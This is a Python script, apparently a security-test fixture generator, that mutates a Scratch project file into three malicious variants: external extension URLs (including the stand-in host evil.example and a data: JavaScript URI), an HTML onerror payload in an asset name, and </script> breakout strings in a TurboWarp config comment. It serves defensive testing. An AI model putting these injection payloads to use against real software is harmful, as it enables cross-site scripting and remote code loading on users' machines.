"""セキュリティテスト用の、わざと悪い sb3 を timer.sb3 から作る (tests/security.mjs が使う)。
   実行: py -3.12 -I tests/fixtures/make-evil.py   → tests/fixtures/evil-*.sb3"""
import json
import os
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "timer.sb3")


def build(name, mutate):
    with zipfile.ZipFile(SRC) as z:
        files = {n: z.read(n) for n in z.namelist()}
    project = json.loads(files["project.json"])
    mutate(project, files)
    files["project.json"] = json.dumps(project, ensure_ascii=False).encode("utf-8")
    with zipfile.ZipFile(os.path.join(HERE, name), "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)


def stage(p):
    return next(t for t in p["targets"] if t["isStage"])


# 1. 外部の拡張機能 (http と data: の 2 つ) を読み込ませようとする
def ext(p, files):
    p["extensions"] = ["evilhttp", "evildata"]
    p["extensionURLs"] = {
        "evilhttp": "https://evil.example/evil.js",
        "evildata": "data:application/javascript,window.__pwned%3D1%3Bclass%20E%7BgetInfo()%7Breturn%7Bid%3A%22evildata%22%2Cblocks%3A%5B%5D%7D%7D%7DScratch.extensions.register(new%20E())",
    }
    blocks = stage(p)["blocks"]
    blocks["evil1"] = {"opcode": "evilhttp_run", "next": None, "parent": None, "inputs": {}, "fields": {}, "shadow": False, "topLevel": True, "x": 0, "y": 0}
    blocks["evil2"] = {"opcode": "evildata_run", "next": None, "parent": None, "inputs": {}, "fields": {}, "shadow": False, "topLevel": True, "x": 0, "y": 0}


# 2. 抜けている素材の名前に HTML を仕込む (ツールの画面に名前を出すところ)
def asset_name(p, files):
    stage(p)["sounds"].append({"name": "x", "assetId": "x", "dataFormat": "wav", "md5ext": "<img src=x onerror=window.__xss1=1>.wav", "rate": 22050, "sampleCount": 1})


# 3. TurboWarp の設定コメントに </script> を仕込む (出力の index.html に入るところ)
def config(p, files):
    text = 'Configuration for https://turbowarp.org/\n{"width":360,"height":780,"framerate":"30</script><script>window.__xss2=1</script>","runtimeOptions":{"maxClones":"</script><script>window.__xss3=1</script>"}} // _twconfig_'
    for c in stage(p)["comments"].values():
        if "_twconfig_" in c.get("text", ""):
            c["text"] = text


build("evil-extension.sb3", ext)
build("evil-asset-name.sb3", asset_name)
build("evil-config.sb3", config)
print("ok")
